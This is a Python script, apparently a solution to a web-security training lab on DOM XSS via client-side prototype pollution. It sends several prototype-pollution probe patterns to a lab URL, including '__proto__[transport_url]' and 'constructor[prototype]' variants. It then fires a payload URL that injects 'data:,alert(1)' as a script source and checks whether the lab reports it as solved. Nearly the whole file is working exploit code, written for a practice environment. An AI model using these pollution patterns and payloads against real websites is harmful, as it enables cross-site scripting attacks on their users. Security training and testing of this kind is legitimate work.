# python prototype_pollution_solution_1.py -t https://0a43006c04341b9080d962b600220036.web-security-academy.net/ --proxy http://127.0.0.1:8080

import httpx
import argparse
import urllib.parse


class PrototypePollutionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = httpx.Client(
            http2=True, 
            timeout=30, 
            verify=False, 
            proxy=proxy, 
            follow_redirects=True
        )

    def discover_sources(self):
        patterns = [
            "__proto__[test_prop]=test",
            "__proto__.test_prop=test",
            "constructor[prototype][test_prop]=test",
            "constructor.prototype.test_prop=test",
            "__proto__[transport_url]=test",
        ]
        return [p for p in patterns if self.session.get(f"{self.url}/?{p}").status_code == 200]

    def build_payload_url(self, gadget_value="data:,alert(1)", source_pattern="__proto__[transport_url]"):
        return f"{self.url}/?{source_pattern}={urllib.parse.quote(gadget_value, safe='')}"

    def trigger(self, gadget_value="data:,alert(1)"):
        url = self.build_payload_url(gadget_value)
        res = self.session.get(url)
        return res, url

    def check_solved(self):
        return "Congratulations, you solved the lab!" in self.session.get(f"{self.url}/").text


def main():
    parser = argparse.ArgumentParser(description="Lab: DOM XSS via client-side prototype pollution")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit = PrototypePollutionExploit(args.target, args.proxy)

    sources = exploit.discover_sources()
    print(f"[*] Sources: {len(sources)}")

    res, url = exploit.trigger()
    print(f"[*] Exploit URL: {url} → {res.status_code}")

    if exploit.check_solved():
        print("[+] Solved lab!")
    else:
        print("[!] Open URL in browser to confirm")


if __name__ == "__main__":
    main()